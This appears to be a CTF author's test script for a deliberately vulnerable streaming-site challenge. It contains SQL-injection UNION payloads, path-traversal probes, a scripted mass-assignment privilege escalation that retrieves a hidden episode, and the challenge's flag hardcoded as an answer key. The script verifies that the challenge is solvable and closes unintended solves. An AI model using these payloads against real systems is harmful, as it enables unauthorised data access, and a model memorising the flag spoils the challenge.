"""Alpha-flix — unintended-solve checklist, executed against a running instance.

    python verify.py                     # defaults to http://127.0.0.1:5000
    python verify.py --base http://127.0.0.1:5001

Every check registers its own throwaway account so one check can never mask
another (the content route rate limiter is per account).
"""

import argparse
import http.cookiejar
import os
import json
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request

RESULTS = []

FLAG = os.environ.get("EXPECTED_FLAG") or "Alphactf{D0nt_Y3ll_At_m3_N3tfl1x_D03s_1t_T00}"


class Response:
    def __init__(self, status, headers, body):
        self.status = status
        self.headers = {k.lower(): v for k, v in headers.items()}
        self.body = body

    @property
    def text(self):
        return self.body.decode("utf-8", "replace")

    def json(self):
        try:
            return json.loads(self.body.decode("utf-8"))
        except (ValueError, UnicodeDecodeError):
            return None


class Client:
    """Cookie-aware HTTP client (one session per account)."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar)
        )

    def request(self, method, path, body=None, headers=None):
        data = None
        hdrs = dict(headers or {})
        if body is not None:
            data = body if isinstance(body, bytes) else json.dumps(body).encode()
            hdrs.setdefault("Content-Type", "application/json")
        req = urllib.request.Request(self.base + path, data=data, method=method)
        for key, value in hdrs.items():
            req.add_header(key, value)
        try:
            with self.opener.open(req, timeout=30) as resp:
                return Response(resp.status, dict(resp.headers), resp.read())
        except urllib.error.HTTPError as exc:
            return Response(exc.code, dict(exc.headers), exc.read())

    def get(self, path, **kwargs):
        return self.request("GET", path, **kwargs)

    def post(self, path, body=None, **kwargs):
        return self.request("POST", path, body=body, **kwargs)

    def patch(self, path, body=None, **kwargs):
        return self.request("PATCH", path, body=body, **kwargs)


def new_user(base, plan=None):
    """Register a throwaway account and walk it to `plan` through the real funnel."""
    client = Client(base)
    suffix = secrets.token_hex(4)
    payload = {
        "username": f"hx{suffix}",
        "email": f"hx{suffix}@example.test",
        "password": "CheckMe-1234",
    }
    if plan is not None:
        payload["plan"] = plan
    res = client.post("/api/register", payload)
    user = (res.json() or {}).get("user")
    if res.status != 201 or not user:
        raise SystemExit(f"could not register a test account: {res.status} {res.text[:200]}")

    # Registration always lands on 'free'; reach other plans the long way round.
    if plan in ("plus", "premium"):
        client.patch("/api/account/update", {"plan": "plus"})
    if plan == "premium":
        client.post("/api/account/upgrade", {"plan": "premium"})
    actual = ((client.get("/api/me").json() or {}).get("user") or {}).get("plan")
    if actual != (plan or "free"):
        raise SystemExit(f"could not reach plan {plan!r} (stuck on {actual!r})")
    return client, user


def check(number, title, fn):
    try:
        passed, detail = fn()
    except Exception as exc:  # noqa: BLE001 - a crashed check is a failed check
        passed, detail = False, f"check crashed: {exc.__class__.__name__}: {exc}"
    RESULTS.append((number, title, passed, detail))
    mark = "PASS" if passed else "FAIL"
    print(f"  [{mark}] {number:>2}. {title}\n         {detail}")
    return passed


# --------------------------------------------------------------------------
# Checklist
# --------------------------------------------------------------------------
def c1_register_ignores_plan(base):
    details = []
    for requested in ("premium", "plus"):
        client = Client(base)
        suffix = secrets.token_hex(4)
        res = client.post("/api/register", {
            "username": f"hx{suffix}",
            "email": f"hx{suffix}@example.test",
            "password": "CheckMe-1234",
            "plan": requested,
        })
        user = (res.json() or {}).get("user") or {}
        me = (client.get("/api/me").json() or {}).get("user") or {}
        details.append(f"registered with plan={requested!r} -> {user.get('plan')!r} (me: {me.get('plan')!r})")
        if res.status != 201 or user.get("plan") != "free" or me.get("plan") != "free":
            return False, "; ".join(details)
    return True, "; ".join(details)


def c2_update_rejects_premium(base):
    client, _ = new_user(base)
    res = client.patch("/api/account/update", {"plan": "premium"})
    after = (client.get("/api/me").json() or {}).get("user") or {}
    ok = res.status == 403 and after.get("plan") == "free"
    return ok, f"free -> premium in one PATCH: HTTP {res.status}, plan now {after.get('plan')!r}"


def c3_upgrade_requires_plus(base):
    client, _ = new_user(base)
    res = client.post("/api/account/upgrade", {"plan": "premium"})
    after = (client.get("/api/me").json() or {}).get("user") or {}
    ok = res.status == 403 and after.get("plan") == "free"
    return ok, f"free -> upgrade without Plus: HTTP {res.status}, plan now {after.get('plan')!r}"


def c4_bruteforce_and_rate_limit(base):
    client, _ = new_user(base, plan="premium")
    codes = []
    for guess in list(range(1, 41)) + ["0", "9", "ep-08", "episode8"]:
        codes.append(client.get(f"/api/episodes/{guess}").status)
    hits = [c for c in codes if c == 200]
    throttled = [c for c in codes if c == 429]
    surprising = [c for c in codes if c not in (200, 403, 429)]
    ok = not hits and throttled and not surprising
    return ok, (f"{len(codes)} sequential/guessed ids -> 200s: {len(hits)}, "
                f"403s: {codes.count(403)}, 429s: {len(throttled)}, other: {sorted(set(surprising))}")


def c5_locked_and_missing_identical(base):
    client, _ = new_user(base, plan="plus")
    listing = (client.get("/api/episodes").json() or {}).get("episodes") or []
    locked = next((e for e in listing if e["locked"]), None)
    if locked is None:
        return False, "no locked episode visible to a Plus account"
    locked_res = client.get(f"/api/episodes/{locked['id']}")
    missing_res = client.get(f"/api/episodes/{'f' * 32}")
    same = (locked_res.status == missing_res.status
            and locked_res.body == missing_res.body
            and locked_res.headers.get("content-type") == missing_res.headers.get("content-type"))
    return same, (f"locked: HTTP {locked_res.status} {locked_res.text.strip()[:60]!r} | "
                  f"missing: HTTP {missing_res.status} {missing_res.text.strip()[:60]!r}")


def c6_search_gated_by_plan(base, hidden_id=None):
    outcomes = []
    for plan in ("free", "premium"):
        client, _ = new_user(base, plan=plan)
        res = client.get("/api/episodes/search?title=Episode")
        payload = res.text
        leaked = "results" in payload
        outcomes.append(f"{plan}: HTTP {res.status}{' (leaked results!)' if leaked else ''}")
        if res.status != 403 or leaked:
            return False, "; ".join(outcomes)
    return True, "; ".join(outcomes) + " — gated before the query runs"


def c7_no_path_from_injection(base):
    client, _ = new_user(base, plan="plus")
    payloads = [
        "' UNION SELECT id,content_path FROM episodes WHERE visibility='hidden'-- -",
        "' UNION SELECT NULL,content_path FROM episodes-- -",
        "' UNION SELECT id,content_path,1 FROM episodes-- -",
        "' UNION SELECT 1,2,3-- -",
        "' UNION SELECT content_path FROM episodes-- -",
    ]
    notes = []
    for payload in payloads:
        res = client.get("/api/episodes/search?title=" + urllib.parse.quote(payload, safe=""))
        text = res.text
        bad = "episode8.mp4" in text or "flag/" in text or "assets/flag" in text
        notes.append(f"HTTP {res.status}{' LEAKED' if bad else ''}")
        if bad:
            return False, f"{payload!r} -> {res.status} leaked a usable path: {text[:120]}"
    return True, f"{len(payloads)} path/column probes -> {', '.join(notes)}; no usable media path returned"


def c8_flag_not_web_reachable(base):
    client = Client(base)  # no session at all
    probes = [
        "/assets/flag/episode8.mp4",
        "/static/assets/flag/episode8.mp4",
        "/assets/episodes/../flag/episode8.mp4",
        "/static/../assets/flag/episode8.mp4",
        "/assets/flag/",
        "/assets/../assets/flag/episode8.mp4",
    ]
    codes = []
    for path in probes:
        res = client.get(path)
        codes.append(f"{path} -> {res.status}")
        if res.status == 200 and len(res.body) > 1000:
            return False, f"{path} served the flag media ({len(res.body)} bytes)"
    return True, "; ".join(codes)


def c9_hidden_episode_never_listed(base, hidden_id=None):
    notes = []
    for plan in ("free", "plus", "premium"):
        client, _ = new_user(base, plan=plan)
        res = client.get("/api/episodes")
        episodes = (res.json() or {}).get("episodes", [])
        numbers = sorted(e["number"] for e in episodes)
        if plan == "free":
            ok = episodes == []
            notes.append(f"free -> {len(episodes)} episodes")
            if not ok:
                return False, "; ".join(notes)
            continue
        ok = numbers == [1, 2, 3, 4, 5, 6, 7, 9, 10]
        if hidden_id and any(e["id"] == hidden_id for e in episodes):
            ok = False
            notes.append(f"{plan} -> hidden row leaked into listing")
        if "content_path" in res.text:
            ok = False
            notes.append(f"{plan} -> listing exposes content_path")
        notes.append(f"{plan} -> numbers {numbers}")
        if not ok:
            return False, "; ".join(notes)
    return True, "; ".join(notes)


def c10_no_debug_or_sql_leak(base):
    client, _ = new_user(base, plan="plus")
    markers = ["Traceback", "sqlite3.", "OperationalError", "syntax error", "werkzeug",
               "Debugger", 'SECRET_KEY', "password_hash", "File \"", "line 1,"]
    probes = [
        ("GET", "/api/episodes/search?title=%27", None),
        ("GET", "/api/episodes/search?title=%25%27%20AND%201%3D2%20UNION%20SELECT%201%2C2%2C3--", None),
        ("GET", "/api/episodes/not-a-real-id", None),
        ("GET", "/api/does-not-exist", None),
        ("DELETE", "/api/episodes", None),
        ("POST", "/api/register", b"{not json"),
        ("POST", "/api/account/upgrade", b"[]"),
        ("GET", "/nope", None),
    ]
    found = []
    for method, path, body in probes:
        res = client.request(method, path, body=body)
        for marker in markers:
            if marker in res.text:
                found.append(f"{path} leaked {marker!r}")
    return not found, ("no stack trace, SQL text or debug output in %d probes" % len(probes)
                       if not found else "; ".join(found))


def c11_no_cors_no_debug_routes(base):
    client, _ = new_user(base)
    res = client.get("/api/me", headers={"Origin": "https://evil.example"})
    cors = [k for k in res.headers if k.startswith("access-control-")]
    routes = ["/admin", "/debug", "/api/admin", "/console", "/api/debug", "/api/users", "/static/app.cfg"]
    route_codes = {path: client.get(path).status for path in routes}
    ok = not cors and all(code in (404, 405) for code in route_codes.values())
    return ok, (f"CORS headers: {cors or 'none'}; extra routes: {route_codes}")


def c12_unknown_plan_strings(base):
    notes = []
    cases = ["admin", " Premium", "PREMIUM", "premium ", "gold", ""]
    client, _ = new_user(base)
    for value in cases:
        res = client.patch("/api/account/update", {"plan": value})
        plan = (client.get("/api/me").json() or {}).get("user", {}).get("plan")
        notes.append(f"update {value!r} -> {res.status}, plan {plan!r}")
        if plan != "free":
            return False, "; ".join(notes)

    on_plus, _ = new_user(base, plan="plus")
    for value in cases:
        res = on_plus.post("/api/account/upgrade", {"plan": value})
        plan = (on_plus.get("/api/me").json() or {}).get("user", {}).get("plan")
        notes.append(f"upgrade {value!r} -> {res.status}, plan {plan!r}")
        if plan != "plus":
            return False, "; ".join(notes)
    return True, "; ".join(notes)


# --------------------------------------------------------------------------
# Intended solve path (proves the challenge is actually solvable)
# --------------------------------------------------------------------------
def intended_solve(base):
    print("\nIntended solve path")
    steps = []

    def step(label, ok, detail=""):
        steps.append((label, ok, detail))
        print(f"  [{'PASS' if ok else 'FAIL'}] {label}\n         {detail}")
        return ok

    client, user = new_user(base)
    step("register -> plan free", user["plan"] == "free", f"plan={user['plan']!r}")

    listing = (client.get("/api/episodes").json() or {}).get("episodes", [])
    step("free sees no episodes", listing == [], f"{len(listing)} episodes returned")

    res = client.patch("/api/account/update", {"plan": "plus"})
    plan = ((res.json() or {}).get("user") or {}).get("plan")
    step("mass assignment #1: free -> plus", res.status == 200 and plan == "plus",
         f"HTTP {res.status}, plan={plan!r}")

    episodes = (client.get("/api/episodes").json() or {}).get("episodes", [])
    numbers = sorted(e["number"] for e in episodes)
    unlocked = [e["number"] for e in episodes if not e["locked"]]
    step("catalog shows the numbering gap", numbers == [1, 2, 3, 4, 5, 6, 7, 9, 10],
         f"numbers={numbers}, unlocked={unlocked}")

    def search(payload):
        res = client.get("/api/episodes/search?title=" + urllib.parse.quote(payload, safe=""))
        return res, (res.json() or {}).get("results")

    res, _ = search("' UNION SELECT NULL-- -")
    step("1-column UNION fails", res.status == 400, f"HTTP {res.status}")

    res, rows = search("' UNION SELECT NULL,NULL-- -")
    step("2-column UNION confirms the shape", res.status == 200,
         f"HTTP {res.status}, {len(rows or [])} rows returned")

    res, rows = search("' UNION SELECT 'A1','B2'-- -")
    ordered = any(r["id"] == "A1" and r["title"] == "B2" for r in (rows or []))
    step("column order confirmed", res.status == 200 and ordered, f"rows={len(rows or [])} incl. A1/B2={ordered}")

    res, rows = search("' UNION SELECT sqlite_version(),2-- -")
    version = next((r["id"] for r in (rows or []) if str(r["id"]).count(".") == 2), None)
    step("engine fingerprinted as SQLite", res.status == 200 and bool(version),
         f"sqlite_version() = {version}")

    res, rows = search("' UNION SELECT count(*),'x' FROM episodes WHERE visibility='hidden'-- -")
    hidden_count = next((r["id"] for r in (rows or []) if str(r["id"]).isdigit()), None)
    step("exactly one hidden row", res.status == 200 and str(hidden_count) == "1",
         f"hidden rows = {hidden_count}")

    res, rows = search("' UNION SELECT id,title FROM episodes WHERE visibility='hidden'-- -")
    # UNION rows are appended to the base result set, so pick the Episode 8 row by name.
    hidden = next((r for r in (rows or []) if r.get("title") == "Episode 8"), None)
    leaked = next((r for r in (rows or []) if r.get("title") != "Episode 8"), None)
    step("hidden episode id leaked", bool(hidden) and hidden.get("id") != leaked.get("id"),
         f"hidden id={hidden.get('id') if hidden else None} ({len(rows or [])} rows returned)")

    if not hidden:
        return steps

    res = client.get(f"/api/episodes/{hidden['id']}")
    step("hidden id still gated on Plus", res.status == 403 and not res.headers.get("x-flag"),
         f"HTTP {res.status} {res.text.strip()[:60]!r}, X-Flag={res.headers.get('x-flag')!r}")

    res = client.post("/api/account/upgrade", {"plan": "premium"})
    plan = ((res.json() or {}).get("user") or {}).get("plan")
    step("mass assignment #2: plus -> premium", res.status == 200 and plan == "premium",
         f"HTTP {res.status}, plan={plan!r}")

    res = client.get(f"/api/episodes/{hidden['id']}", headers={"Range": "bytes=0-1023"})
    ok = res.status in (200, 206) and res.headers.get("content-type", "").startswith("video/mp4")
    step("premium fetches the hidden MP4 through the gated route", ok,
         f"HTTP {res.status}, {res.headers.get('content-type')}, {len(res.body)} bytes")

    flag = res.headers.get("x-flag")
    step("gated route hands over the flag", res.status in (200, 206) and flag == FLAG,
         f"X-Flag={flag!r}")

    return steps


def main():
    parser = argparse.ArgumentParser(description="Alpha-flix unintended-solve checklist")
    parser.add_argument("--base", default="http://127.0.0.1:5000")
    parser.add_argument("--skip-solve", action="store_true")
    parser.add_argument("--json", action="store_true", help="machine-readable output")
    args = parser.parse_args()

    # The injection check needs the hidden id to cross-check check 6/9 expectations.
    probe, _ = new_user(args.base, plan="plus")
    res = probe.get("/api/episodes/search?title="
                    + urllib.parse.quote("' UNION SELECT id,title FROM episodes WHERE visibility='hidden'-- -", safe=""))
    rows = (res.json() or {}).get("results") or []
    hidden_row = next((r for r in rows if r.get("title") == "Episode 8"), None)
    hidden_id = hidden_row["id"] if hidden_row else None

    print(f"Alpha-flix checklist against {args.base}\n")
    checks = [
        ("Register payload cannot set the plan", lambda: c1_register_ignores_plan(args.base)),
        ("/api/account/update refuses premium from free", lambda: c2_update_rejects_premium(args.base)),
        ("/api/account/upgrade refuses an account without Plus", lambda: c3_upgrade_requires_plus(args.base)),
        ("Episode ids are unguessable and rate limiting engages", lambda: c4_bruteforce_and_rate_limit(args.base)),
        ("Locked and nonexistent ids answer identically", lambda: c5_locked_and_missing_identical(args.base)),
        ("Search is 403 for free and premium", lambda: c6_search_gated_by_plan(args.base, hidden_id)),
        ("Injection cannot reach a usable media path", lambda: c7_no_path_from_injection(args.base)),
        ("Flag media is not web-reachable", lambda: c8_flag_not_web_reachable(args.base)),
        ("Hidden episode never appears in listings", lambda: c9_hidden_episode_never_listed(args.base, hidden_id)),
        ("No stack traces, SQL text or debug leaks", lambda: c10_no_debug_or_sql_leak(args.base)),
        ("No wide-open CORS, no debug/admin routes", lambda: c11_no_cors_no_debug_routes(args.base)),
        ("Unknown or disguised plan strings rejected", lambda: c12_unknown_plan_strings(args.base)),
    ]
    for index, (title, fn) in enumerate(checks, start=1):
        check(index, title, fn)

    steps = [] if args.skip_solve else intended_solve(args.base)

    passed = sum(1 for _, _, ok, _ in RESULTS if ok)
    print(f"\nChecklist: {passed}/{len(RESULTS)} passed")
    if steps:
        solved = sum(1 for _, ok, _ in steps if ok)
        print(f"Intended solve: {solved}/{len(steps)} steps passed")

    if args.json:
        print(json.dumps({
            "checklist": [{"id": n, "title": t, "passed": ok, "detail": d} for n, t, ok, d in RESULTS],
            "solve": [{"step": s, "passed": ok, "detail": d} for s, ok, d in steps],
        }, indent=2))

    return 0 if passed == len(RESULTS) else 1


if __name__ == "__main__":
    sys.exit(main())
